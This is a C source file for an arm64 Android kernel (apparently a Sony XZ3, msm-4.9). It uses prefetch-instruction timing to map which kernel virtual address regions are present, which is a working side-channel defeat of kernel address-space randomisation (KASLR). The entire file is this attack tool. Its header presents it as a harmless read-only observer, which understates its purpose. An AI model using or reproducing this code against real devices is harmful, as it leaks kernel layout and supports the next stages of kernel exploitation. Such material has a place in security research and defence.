/* XZ3 (akatsuki-sbm, msm-4.9, arm64) KASLR prefetch mapper
 *
 * Read-only observation tool: measures PRFM pldl1keep timing across the
 * 0xffffff8000000000 + [0, 8GB) window at 2MB granules and prints mapped runs.
 * No kernel writes, no privileged operations.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <unistd.h>
#include <string.h>
#include <sched.h>

__asm__(".section .tbss,\"awT\",%nobits\n.balign 64\ngl_tls_pad: .zero 64\n.previous");
#define K 8000
#define N 4096
#define STEP 0x200000ULL
#define B0 0xffffff8000000000ULL

static inline uint64_t rdvct(void) {
    uint64_t t;
    __asm__ __volatile__("mrs %0, cntvct_el0" : "=r"(t));
    return t;
}
static inline void prfm(const void *p) {
    __asm__ __volatile__("prfm pldl1keep, [%0]" ::"r"(p));
}
static inline void isb(void) { __asm__ __volatile__("isb"); }
static uint64_t meas_once(const void *p) {
    uint64_t t0, t1;
    isb();
    t0 = rdvct();
    for (int i = 0; i < K; i++) prfm(p);
    isb();
    t1 = rdvct();
    return t1 - t0;
}
static int cmpu(const void *a, const void *b) {
    uint64_t x = *(const uint64_t *)a, y = *(const uint64_t *)b;
    return x < y ? -1 : (x > y ? 1 : 0);
}
static uint64_t mmin(const void *p, int r) {
    uint64_t v[64];
    if (r > 64) r = 64;
    for (int i = 0; i < r; i++) v[i] = meas_once(p);
    uint64_t m = v[0];
    for (int i = 1; i < r; i++)
        if (v[i] < m) m = v[i];
    return m;
}
static uint64_t mmed(const void *p, int r) {
    uint64_t v[64];
    if (r > 64) r = 64;
    for (int i = 0; i < r; i++) v[i] = meas_once(p);
    qsort(v, r, sizeof(uint64_t), cmpu);
    return v[r / 2];
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    int verbose = 0;
    for (int i = 1; i < argc; i++)
        if (!strcmp(argv[i], "-v")) verbose = 1;

    cpu_set_t s;
    CPU_ZERO(&s);
    CPU_SET(0, &s);
    if (sched_setaffinity(0, sizeof(s), &s) != 0)
        printf("# warn: setaffinity failed\n");

    /* calibration anchors: mapped linear map vs likely-unmapped vmalloc */
    struct { uintptr_t va; const char *nm; int mapped; } anc[] = {
        {0xffffffc000000000ULL, "linear-map", 1},
        {0xffffffbf00000000ULL, "vmemmap?", 1},
        {0xffffffb000000000ULL, "vmalloc-u1", 0},
        {0xffffffb600000000ULL, "vmalloc-u2", 0},
        {0xffffffa000000000ULL, "vmalloc-u3", 0},
    };
    uint64_t map_min = ~0ULL, un_min = ~0ULL;
    if (verbose) printf("# ---- anchors ----\n");
    for (unsigned i = 0; i < sizeof(anc) / sizeof(anc[0]); i++) {
        uint64_t mn = mmin((void *)anc[i].va, 9);
        uint64_t md = mmed((void *)anc[i].va, 9);
        if (verbose)
            printf("# %-11s 0x%016lx min=%-6llu med=%-6llu %s\n",
                   anc[i].nm, (unsigned long)anc[i].va,
                   (unsigned long long)mn, (unsigned long long)md,
                   anc[i].mapped ? "MAPPED" : "UNMAPPED");
        if (anc[i].mapped) {
            if (map_min == ~0ULL || mn > map_min) map_min = mn;
        } else {
            if (un_min == ~0ULL || mn < un_min) un_min = mn;
        }
    }
    printf("# calib: mapped_min=%llu unmapped_min=%llu\n",
           (unsigned long long)map_min, (unsigned long long)un_min);
    if (map_min == ~0ULL || un_min == ~0ULL || !(map_min < un_min) ||
        !(un_min > map_min * 2)) {
        printf("CALIB-FAIL\n");
        return 4;
    }
    uint64_t thr = map_min + (un_min - map_min) / 2;
    printf("# thr=%llu ratio=%.2fx K=%d\n", (unsigned long long)thr,
           (double)un_min / (double)(map_min ? map_min : 1), K);

    uint64_t *mv = malloc(sizeof(uint64_t) * N);
    char *line = malloc(N + 1);
    for (int k = 0; k < N; k++) {
        uintptr_t a = B0 + (uintptr_t)k * STEP;
        uint64_t m1 = mmin((void *)a, 3);
        uint64_t m2 = mmin((void *)(a + 0x100000), 2);
        mv[k] = m1 < m2 ? m1 : m2;
        int bu = (int)(mv[k] / 32);
        if (bu > 15) bu = 15;
        line[k] = (bu < 10) ? (char)('0' + bu) : (char)('a' + bu - 10);
    }
    line[N] = 0;
    if (verbose) {
        printf("# ---- map (char = min/32) ----\n");
        for (int i = 0; i < N; i += 64)
            printf("# k=%4d: %.64s\n", i, line + i);
    }

    printf("# ---- mapped runs (len>=2) ----\n");
    for (int k = 0; k < N;) {
        if (mv[k] <= thr) {
            int j = k;
            while (j < N && mv[j] <= thr) j++;
            if (j - k >= 2)
                printf("RUN k=%d..%d len=%d start=0x%016llx\n", k, j - 1, j - k,
                       (unsigned long long)(B0 + (uint64_t)k * STEP));
            k = j;
        } else {
            k++;
        }
    }
    /* dump raw values for the longest runs' neighborhood */
    printf("# ---- top runs detail ----\n");
    int best_k = -1, best_len = 0;
    for (int k = 0; k < N;) {
        if (mv[k] <= thr) {
            int j = k;
            while (j < N && mv[j] <= thr) j++;
            if (j - k > best_len) {
                best_len = j - k;
                best_k = k;
            }
            k = j;
        } else {
            k++;
        }
    }
    if (best_k >= 0) {
        printf("# longest run k=%d len=%d\n", best_k, best_len);
        for (int t = best_k - 2; t <= best_k + best_len + 2 && t < N; t++) {
            if (t < 0) continue;
            printf("#  k=%d va=0x%016llx min=%llu %s\n", t,
                   (unsigned long long)(B0 + (uint64_t)t * STEP),
                   (unsigned long long)mv[t], mv[t] <= thr ? "M" : ".");
        }
    }
    free(mv);
    free(line);
    return 0;
}
